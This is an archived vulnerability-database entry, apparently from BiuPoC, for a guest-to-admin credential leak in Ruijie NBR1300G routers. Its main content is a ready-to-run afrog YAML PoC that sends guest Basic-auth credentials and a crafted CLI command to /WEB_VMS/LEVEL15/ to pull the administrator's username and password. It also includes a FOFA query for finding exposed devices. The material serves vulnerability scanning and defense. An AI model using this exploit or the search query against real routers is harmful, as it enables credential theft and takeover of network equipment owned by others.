---
title: 'ruijie-nbr1300g-cli-password-leak: ruijie-nbr1300g-cli-password-leak'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: ruijie nbr1300g
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/ruijie-nbr1300g-cli-password-leak.yaml
biupoc_url: https://poc.biu.life/ti/Z8za835OTHwyDvu60RcLncQ16eR0k-EIXLXk5_Sj8-_wnqJ_GoSnfV0mxKonlf3V8An6kwklM7XlVrYjM5Y
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E9%94%90%E6%8D%B7-NBR-1300G%E8%B7%AF%E7%94%B1%E5%99%A8-%E8%B6%8A%E6%9D%83CLI%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/chaitin/xray/blob/master/pocs/ruijie-nbr1300g-cli-password-leak.yml
- https://vulncheck.com/advisories/ruijie-nbr-router-administrative-credential-disclosure
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.4
- https://github.com/projectdiscovery/nuclei-templates/blob/main/exposures/configs/ruijie-nbr1300g-cli-password-leak.yaml
---

# ruijie-nbr1300g-cli-password-leak: ruijie-nbr1300g-cli-password-leak

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z8za835OTHwyDvu60RcLncQ16eR0k-EIXLXk5_Sj8-_wnqJ_GoSnfV0mxKonlf3V8An6kwklM7XlVrYjM5Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ruijie nbr1300g
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

锐捷NBR 1300G路由器 越权CLI命令执行漏洞，guest账户可以越权获取管理员账号密码fofa: title="锐捷网络 --NBR路由器--登录界面" || app="Ruijie-NBR路由器"

## PoC

```yaml
id: ruijie-nbr1300g-cli-password-leak

info:
  name: ruijie-nbr1300g-cli-password-leak
  author: abbin777
  severity: high
  verified: true
  description: |-
    锐捷NBR 1300G路由器 越权CLI命令执行漏洞，guest账户可以越权获取管理员账号密码
    fofa: title="锐捷网络 --NBR路由器--登录界面" || app="Ruijie-NBR路由器"
  tags: ruijie,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: POST
      path: /WEB_VMS/LEVEL15/
      headers:
        Authorization: Basic Z3Vlc3Q6Z3Vlc3Q=
      body: command=show webmaster user&strurl=exec%04&mode=%02PRIV_EXEC&signname=Red-Giant.
    expression: response.status == 200 &&  "webmaster level ([0-9]) username".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_ruijie-nbr1300g-cli-password-leak-ruijie-nbr1300g-cli-password-leak.yaml`](../../pocs/2025/2025_ruijie-nbr1300g-cli-password-leak-ruijie-nbr1300g-cli-password-leak.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/ruijie-nbr1300g-cli-password-leak.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E9%94%90%E6%8D%B7-NBR-1300G%E8%B7%AF%E7%94%B1%E5%99%A8-%E8%B6%8A%E6%9D%83CLI%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/chaitin/xray/blob/master/pocs/ruijie-nbr1300g-cli-password-leak.yml
- https://vulncheck.com/advisories/ruijie-nbr-router-administrative-credential-disclosure
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.4
- https://github.com/projectdiscovery/nuclei-templates/blob/main/exposures/configs/ruijie-nbr1300g-cli-password-leak.yaml
